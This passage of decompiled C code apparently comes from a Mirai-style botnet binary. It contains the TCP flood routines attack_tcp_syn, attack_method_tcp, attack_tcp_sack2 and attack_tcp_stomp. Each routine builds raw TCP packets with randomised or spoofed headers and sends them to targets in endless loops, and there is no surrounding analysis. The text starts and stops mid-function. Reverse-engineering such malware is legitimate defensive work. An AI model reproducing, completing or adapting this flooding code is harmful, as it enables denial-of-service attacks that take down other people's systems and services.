                if (puVar13 == param_1) goto LAB_00009a94;
                if (iVar9 < 1) break;
                *(byte *)(puVar11 + 1) = pbVar10[uVar8];
                iVar12 = iVar9 + -2;
                iVar1 = uVar8 + 2;
                if ((iVar9 == 1) ||
                   (uVar8 = (uint)pbVar10[uVar8 + 1], pbVar10 = pbVar10 + iVar1, iVar12 < (int)uVar8
                   )) break;
              }
            }
          }
        }
      }
      free(__ptr);
      if (__ptr_00 != (undefined4 *)0x0) {
        free_opts(__ptr_00,param_1);
        return;
      }
    }
  }
  return;
}

// ---- attack_tcp_syn @ 00009b18 ----
void attack_tcp_syn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  void *pvVar19;
  uint uVar20;
  ushort uVar21;
  undefined4 uVar22;
  byte *pbVar23;
  uint uVar24;
  sockaddr *__addr;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x19,*DAT_0000a1dc);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
      sleep(1);
    } while( true );
  }
  local_2c[0] = 1;
  iVar18 = setsockopt(__fd,0,3,local_2c,4);
  if (iVar18 == -1) {
    close(__fd);
    do {
      sleep(1);
    } while( true );
  }
  local_2c[0] = 0;
  if (param_1 != 0) {
    do {
      iVar18 = local_2c[0];
      pvVar19 = calloc(0x80,1);
      *(void **)((int)pvVar11 + iVar18 * 4) = pvVar19;
      pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
      *pbVar23 = *pbVar23 & 0x4f | 0x40;
      *pbVar23 = *pbVar23 & 0xf5 | 5;
      pbVar23[1] = bVar1;
      pbVar23[2] = 3;
      pbVar23[3] = 0xac;
      pbVar23[8] = bVar2;
      uVar21 = (ushort)bVar1;
      if (cVar3 != '\0') {
        uVar21 = 0x40;
      }
      pbVar23[9] = 6;
      if (cVar3 != '\0') {
        *(ushort *)(pbVar23 + 6) = uVar21;
      }
      *(int *)(pbVar23 + 0xc) = iVar17;
      uVar22 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
      *(ushort *)(pbVar23 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 & 0xff) << 8);
      *(undefined4 *)(pbVar23 + 0x10) = uVar22;
      *(ushort *)(pbVar23 + 0x14) =
           (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
      pbVar23[0x20] = pbVar23[0x20] & 0xaf | 0xa0;
      pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
      *(uint *)(pbVar23 + 0x18) = (uint)(iVar15 << 0x18) >> 0x10 | (uint)(iVar15 << 0x10) >> 0x18;
      pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
      *(ushort *)(pbVar23 + 0x16) =
           (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
      pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
      pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
      pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
      pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
      pbVar23[0x28] = 2;
      pbVar23[0x29] = 4;
      uVar20 = rand_next();
      iVar18 = ((uVar20 & 0xf) + 0x578) * 0x10000;
      *(ushort *)(pbVar23 + 0x2a) =
           (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
      pbVar23[0x2c] = 4;
      pbVar23[0x2e] = 8;
      pbVar23[0x2f] = 10;
      pbVar23[0x2d] = 2;
      uVar22 = rand_next();
      pbVar23[0x3b] = 6;
      *(undefined4 *)(pbVar23 + 0x30) = uVar22;
      pbVar23[0x34] = 0;
      pbVar23[0x35] = 0;
      pbVar23[0x36] = 0;
      pbVar23[0x37] = 0;
      pbVar23[0x38] = 1;
      pbVar23[0x3a] = 3;
      pbVar23[0x39] = 3;
      local_2c[0] = local_2c[0] + 1;
    } while (local_2c[0] < (int)param_1);
  }
  do {
    do {
    } while (param_1 == 0);
    do {
      local_2c[0] = 0;
      do {
        iVar18 = local_2c[0] * 0x18 + param_2;
        pvVar19 = *(void **)((int)pvVar11 + local_2c[0] * 4);
        if (*(byte *)(iVar18 + 0x14) < 0x20) {
          uVar24 = *(uint *)(iVar18 + 0x10);
          uVar20 = rand_next();
          uVar20 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                   uVar24 << 0x18) + (uVar20 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
          *(uint *)((int)pvVar19 + 0x10) =
               uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
               uVar20 * 0x1000000;
        }
        if (iVar17 == -1) {
          uVar22 = rand_next();
          *(undefined4 *)((int)pvVar19 + 0xc) = uVar22;
        }
        if ((uVar12 & 0xffff) == 0xffff) {
          uVar10 = rand_next();
          *(undefined2 *)((int)pvVar19 + 4) = uVar10;
        }
        if ((uVar13 & 0xffff) == 0xffff) {
          uVar10 = rand_next();
          *(undefined2 *)((int)pvVar19 + 0x14) = uVar10;
        }
        if ((uVar14 & 0xffff) == 0xffff) {
          uVar10 = rand_next();
          *(undefined2 *)((int)pvVar19 + 0x16) = uVar10;
        }
        if (iVar15 == 0xffff) {
          uVar22 = rand_next();
          *(undefined4 *)((int)pvVar19 + 0x18) = uVar22;
        }
        if (iVar16 == 0xffff) {
          uVar22 = rand_next();
          *(undefined4 *)((int)pvVar19 + 0x1c) = uVar22;
        }
        if (bVar4 != 0) {
          uVar10 = rand_next();
          *(undefined2 *)((int)pvVar19 + 0x26) = uVar10;
        }
        *(undefined2 *)((int)pvVar19 + 10) = 0;
        uVar10 = checksum_generic(pvVar19,0x14);
        *(undefined2 *)((int)pvVar19 + 10) = uVar10;
        *(undefined2 *)((int)pvVar19 + 0x24) = 0;
        uVar10 = checksum_tcpudp(pvVar19,(int)pvVar19 + 0x14,0x9803,0x398);
        *(undefined2 *)((int)pvVar19 + 0x24) = uVar10;
        __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
        *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar19 + 0x16);
        sendto(__fd,pvVar19,0x3ac,0x4000,__addr,0x10);
        local_2c[0] = local_2c[0] + 1;
      } while (local_2c[0] < (int)param_1);
    } while (param_1 != 0);
  } while( true );
}

// ---- attack_method_tcp @ 0000a1e0 ----
void attack_method_tcp(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  void *pvVar19;
  uint uVar20;
  ushort uVar21;
  undefined4 uVar22;
  byte *pbVar23;
  uint uVar24;
  sockaddr *__addr;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x19,*DAT_0000a888);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar18 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar18 = local_2c[0];
          pvVar19 = calloc(0x80,1);
          *(void **)((int)pvVar11 + iVar18 * 4) = pvVar19;
          pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar1;
          pbVar23[8] = bVar2;
          pbVar23[2] = 0;
          pbVar23[3] = 0x3c;
          uVar21 = (ushort)bVar2;
          if (cVar3 != '\0') {
            uVar21 = 0x40;
          }
          pbVar23[9] = 6;
          if (cVar3 != '\0') {
            *(ushort *)(pbVar23 + 6) = uVar21;
          }
          *(int *)(pbVar23 + 0xc) = iVar17;
          uVar22 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar23 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 & 0xff) << 8);
          *(undefined4 *)(pbVar23 + 0x10) = uVar22;
          *(ushort *)(pbVar23 + 0x14) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          pbVar23[0x20] = pbVar23[0x20] & 0xaf | 0xa0;
          pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar23 + 0x18) =
               (uint)(iVar15 << 0x18) >> 0x10 | (uint)(iVar15 << 0x10) >> 0x18;
          pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
          *(ushort *)(pbVar23 + 0x16) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
          pbVar23[0x28] = 2;
          pbVar23[0x29] = 4;
          uVar20 = rand_next();
          iVar18 = ((uVar20 & 0xf) + 0x578) * 0x10000;
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
          pbVar23[0x2c] = 4;
          pbVar23[0x2e] = 8;
          pbVar23[0x2f] = 10;
          pbVar23[0x2d] = 2;
          uVar22 = rand_next();
          pbVar23[0x3b] = 6;
          *(undefined4 *)(pbVar23 + 0x30) = uVar22;
          pbVar23[0x34] = 0;
          pbVar23[0x35] = 0;
          pbVar23[0x36] = 0;
          pbVar23[0x37] = 0;
          pbVar23[0x38] = 1;
          pbVar23[0x3a] = 3;
          pbVar23[0x39] = 3;
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar18 = local_2c[0] * 0x18 + param_2;
            pvVar19 = *(void **)((int)pvVar11 + local_2c[0] * 4);
            if (*(byte *)(iVar18 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar18 + 0x10);
              uVar20 = rand_next();
              uVar20 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar20 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar19 + 0x10) =
                   uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                   uVar20 * 0x1000000;
            }
            if (iVar17 == -1) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0xc) = uVar22;
            }
            if ((uVar12 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 4) = uVar10;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x14) = uVar10;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x16) = uVar10;
            }
            if (iVar15 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x18) = uVar22;
            }
            if (iVar16 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x1c) = uVar22;
            }
            if (bVar4 != 0) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x26) = uVar10;
            }
            *(undefined2 *)((int)pvVar19 + 10) = 0;
            uVar10 = checksum_generic(pvVar19,0x14);
            *(undefined2 *)((int)pvVar19 + 10) = uVar10;
            *(undefined2 *)((int)pvVar19 + 0x24) = 0;
            uVar10 = checksum_tcpudp(pvVar19,(int)pvVar19 + 0x14,0x2800,0x28);
            *(undefined2 *)((int)pvVar19 + 0x24) = uVar10;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar19 + 0x16);
            sendto(__fd,pvVar19,0x3c,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_sack2 @ 0000a88c ----
void attack_tcp_sack2(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  void *pvVar19;
  uint uVar20;
  undefined4 uVar21;
  uint uVar22;
  byte *pbVar23;
  sockaddr *__addr;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x19,*DAT_0000af78);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar18 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar18 = local_2c[0];
          pvVar19 = calloc(0x80,1);
          *(void **)((int)pvVar11 + iVar18 * 4) = pvVar19;
          pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar1;
          pbVar23[2] = 0;
          pbVar23[3] = 0x3c;
          pbVar23[8] = bVar2;
          pbVar23[9] = 6;
          *(int *)(pbVar23 + 0xc) = iVar17;
          *(ushort *)(pbVar23 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 & 0xff) << 8);
          if (cVar3 != '\0') {
            pbVar23[6] = 0x40;
            pbVar23[7] = 0;
          }
          *(undefined4 *)(pbVar23 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar23 + 0x14) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
          pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
          pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar23[0x20] = pbVar23[0x20] & 0xaf | 0xa0;
          pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
          *(ushort *)(pbVar23 + 0x16) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          *(uint *)(pbVar23 + 0x18) =
               (uint)(iVar15 << 0x18) >> 0x10 | (uint)(iVar15 << 0x10) >> 0x18;
          iVar18 = rand_next();
          iVar18 = (iVar18 + 9000) * 0x10000;
          *(ushort *)(pbVar23 + 0x22) =
               (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
          pbVar23[0x28] = 2;
          pbVar23[0x29] = 4;
          uVar20 = rand_next();
          iVar18 = ((uVar20 & 0xf) + 0x563) * 0x10000;
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
          pbVar23[0x2d] = 2;
          pbVar23[0x2e] = 8;
          pbVar23[0x2f] = 10;
          pbVar23[0x2c] = 4;
          uVar21 = rand_next();
          pbVar23[0x3b] = 6;
          *(undefined4 *)(pbVar23 + 0x30) = uVar21;
          pbVar23[0x34] = 0;
          pbVar23[0x35] = 0;
          pbVar23[0x36] = 0;
          pbVar23[0x37] = 0;
          pbVar23[0x38] = 1;
          pbVar23[0x3a] = 3;
          pbVar23[0x39] = 3;
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar18 = local_2c[0] * 0x18 + param_2;
            pvVar19 = *(void **)((int)pvVar11 + local_2c[0] * 4);
            if (*(byte *)(iVar18 + 0x14) < 0x20) {
              uVar22 = *(uint *)(iVar18 + 0x10);
              uVar20 = rand_next();
              uVar20 = (uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                       uVar22 << 0x18) + (uVar20 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar19 + 0x10) =
                   uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                   uVar20 * 0x1000000;
            }
            if (iVar17 == -1) {
              uVar21 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0xc) = uVar21;
            }
            if ((uVar12 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 4) = uVar10;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x14) = uVar10;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x16) = uVar10;
            }
            if (iVar15 == 0xffff) {
              uVar21 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x18) = uVar21;
            }
            if (iVar16 == 0xffff) {
              uVar21 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x1c) = uVar21;
            }
            if (bVar4 != 0) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x26) = uVar10;
            }
            *(undefined2 *)((int)pvVar19 + 10) = 0;
            uVar10 = checksum_generic(pvVar19,0x14);
            *(undefined2 *)((int)pvVar19 + 10) = uVar10;
            *(undefined2 *)((int)pvVar19 + 0x24) = 0;
            uVar10 = checksum_tcpudp(pvVar19,(int)pvVar19 + 0x14,0x2800,0x28);
            *(undefined2 *)((int)pvVar19 + 0x24) = uVar10;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar19 + 0x16);
            sendto(__fd,pvVar19,0x3c,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_stomp @ 0000af7c ----

void attack_tcp_stomp(size_t param_1,int param_2,undefined4 param_3,byte *param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  void *pvVar14;
  undefined4 *puVar15;
  int iVar16;
  int __fd;
  int iVar17;
  uint uVar18;
  time_t tVar19;
  time_t tVar20;
  undefined4 uVar21;
  ushort uVar22;
  int iVar23;
  void *pvVar24;
  uint uVar25;
  byte *pbVar26;
  sockaddr *__addr;
  undefined1 auStack_150 [20];
  ushort local_13c;
  byte local_12f;
  sockaddr sStack_50;
  sockaddr local_40;
  socklen_t local_30;
  int local_2c [2];
  
  pvVar14 = calloc(param_1,0x10);
  puVar15 = (undefined4 *)calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar11 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar16 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar10 = attack_get_opt_int(param_3,param_4,1,1);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
      sleep(1);
    } while( true );
  }
  local_2c[0] = 1;
  iVar17 = setsockopt(__fd,0,3,local_2c,4);
  if (iVar17 == -1) {
    close(__fd);
    do {
      sleep(1);
    } while( true );
  }
  local_2c[0] = 0;
  if (param_1 != 0) {
    do {
      iVar17 = socket(2,1,0);
      while (iVar17 != -1) {
        uVar18 = fcntl(iVar17,3,0);
        fcntl(iVar17,4,uVar18 | 0x800);
        local_40.sa_family = 2;
        iVar23 = local_2c[0] * 0x18 + param_2;
        if (*(byte *)(iVar23 + 0x14) < 0x20) {
          uVar25 = *(uint *)(iVar23 + 0x10);
          uVar18 = rand_next();
          uVar18 = (uVar25 >> 0x18 | (uVar25 & 0xff0000) >> 8 | (uVar25 & 0xff00) << 8 |
                   uVar25 << 0x18) + (uVar18 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
          local_40.sa_data._2_4_ =
               uVar18 >> 0x18 | (uVar18 & 0xff0000) >> 8 | (uVar18 & 0xff00) << 8 |
               uVar18 * 0x1000000;
        }
        else {
          local_40.sa_data._2_4_ = *(uint *)(iVar23 + 0x10);
        }
        if (uVar12 == 0xffff) {
          local_40.sa_data._0_2_ = rand_next();
        }
        else {
          local_40.sa_data._0_2_ = uVar12 >> 8 | uVar12 << 8;
        }
        connect(iVar17,&local_40,0x10);
        tVar19 = time((time_t *)0x0);
        do {
          local_30 = 0x10;
          uVar18 = recvfrom(__fd,auStack_150,0x100,0x4000,&sStack_50,&local_30);
          iVar23 = local_2c[0];
          if (uVar18 == 0xffffffff) {
            return;
          }
          if ((0x28 < uVar18 && sStack_50.sa_data._2_4_ == local_40.sa_data._2_4_) &&
             (local_13c == local_40.sa_data._0_2_)) {
            if ((local_12f & 0x12) == 0x12) {
              *(undefined4 *)((int)pvVar14 + local_2c[0] * 0x10) = local_40.sa_data._2_4_;
              uVar18 = *(uint *)(param_4 + 4);
              *(uint *)((int)pvVar14 + local_2c[0] * 0x10 + 4) =
                   uVar18 >> 0x18 | (uVar18 & 0xff0000) >> 8 | (uVar18 & 0xff00) << 8 |
                   uVar18 << 0x18;
              uVar18 = *(uint *)(param_4 + 8);
              uVar13 = *(undefined2 *)(param_4 + 2);
              *(ushort *)((int)pvVar14 + local_2c[0] * 0x10 + 0xe) = local_13c;
              *(undefined2 *)((int)pvVar14 + local_2c[0] * 0x10 + 0xc) = uVar13;
              *(uint *)((int)pvVar14 + local_2c[0] * 0x10 + 8) =
                   uVar18 >> 0x18 | (uVar18 & 0xff0000) >> 8 | (uVar18 & 0xff00) << 8 |
                   uVar18 << 0x18;
              pvVar24 = malloc(iVar16 + 0x28U);
              puVar15[iVar23] = pvVar24;
              pbVar26 = (byte *)puVar15[local_2c[0]];
              *pbVar26 = *pbVar26 & 0x4f | 0x40;
              iVar17 = (iVar16 + 0x28U) * 0x10000;
              uVar22 = (ushort)((uint)iVar17 >> 8) | (ushort)(byte)((uint)iVar17 >> 0x18);
              *pbVar26 = *pbVar26 & 0xf5 | 5;
              pbVar26[1] = bVar1;
              *(ushort *)(pbVar26 + 4) = uVar11 >> 8 | uVar11 << 8;
              *(ushort *)(pbVar26 + 2) = uVar22;
              if (cVar3 != '\0') {
                uVar22 = 0x40;
              }
              pbVar26[8] = bVar2;
              pbVar26[9] = 6;
              if (cVar3 != '\0') {
                *(ushort *)(pbVar26 + 6) = uVar22;
              }
              *(undefined4 *)(pbVar26 + 0xc) = *DAT_0000b734;
              *(undefined4 *)(pbVar26 + 0x10) = *(undefined4 *)((int)pvVar14 + local_2c[0] * 0x10);
              uVar21 = *(undefined4 *)((int)pvVar14 + local_2c[0] * 0x10 + 8);
              *(undefined2 *)(pbVar26 + 0x14) =
                   *(undefined2 *)((int)pvVar14 + local_2c[0] * 0x10 + 0xc);
              param_4 = pbVar26 + 0x14;
              *(undefined4 *)(pbVar26 + 0x18) = uVar21;
              uVar21 = *(undefined4 *)((int)pvVar14 + local_2c[0] * 0x10 + 4);
              uVar13 = *(undefined2 *)((int)pvVar14 + local_2c[0] * 0x10 + 0xe);
              pbVar26[0x21] = pbVar26[0x21] | 1;
              *(undefined2 *)(pbVar26 + 0x16) = uVar13;
              *(undefined4 *)(pbVar26 + 0x1c) = uVar21;
              pbVar26[0x20] = pbVar26[0x20] & 0x8f | 0x80;
              pbVar26[0x21] = pbVar26[0x21] | 0x10;
              uVar13 = rand_next();
              pbVar26[0x21] = pbVar26[0x21] & 0xdf | (bVar4 & 1) << 5;
              pbVar26[0x21] = pbVar26[0x21] & 0xef | (bVar5 & 1) << 4;
              pbVar26[0x21] = pbVar26[0x21] & 0xf7 | (bVar6 & 1) << 3;
              pbVar26[0x21] = pbVar26[0x21] & 0xfb | (bVar7 & 1) << 2;
              pbVar26[0x21] = pbVar26[0x21] & 0xfd | (bVar8 & 1) << 1;
              *(undefined2 *)(pbVar26 + 0x22) = uVar13;
              pbVar26[0x21] = bVar9 & 1 | pbVar26[0x21] & 0xfe;
              rand_str(pbVar26 + 0x28,iVar16);
              goto LAB_0000b318;
            }
            if ((local_12f & 5) != 0) break;
          }
          tVar20 = time((time_t *)0x0);
        } while (tVar20 - tVar19 < 0xb);
        close(iVar17);
        iVar17 = socket(2,1,0);
      }
LAB_0000b318:
      local_2c[0] = local_2c[0] + 1;
    } while (local_2c[0] < (int)param_1);
  }
  uVar18 = iVar16 * 0x10000 + 0x140000;
  do {
    do {
      local_2c[0] = 0;
    } while (param_1 == 0);
    pvVar24 = (void *)*puVar15;
    while( true ) {
      if (uVar11 == 0xffff) {
        uVar13 = rand_next();
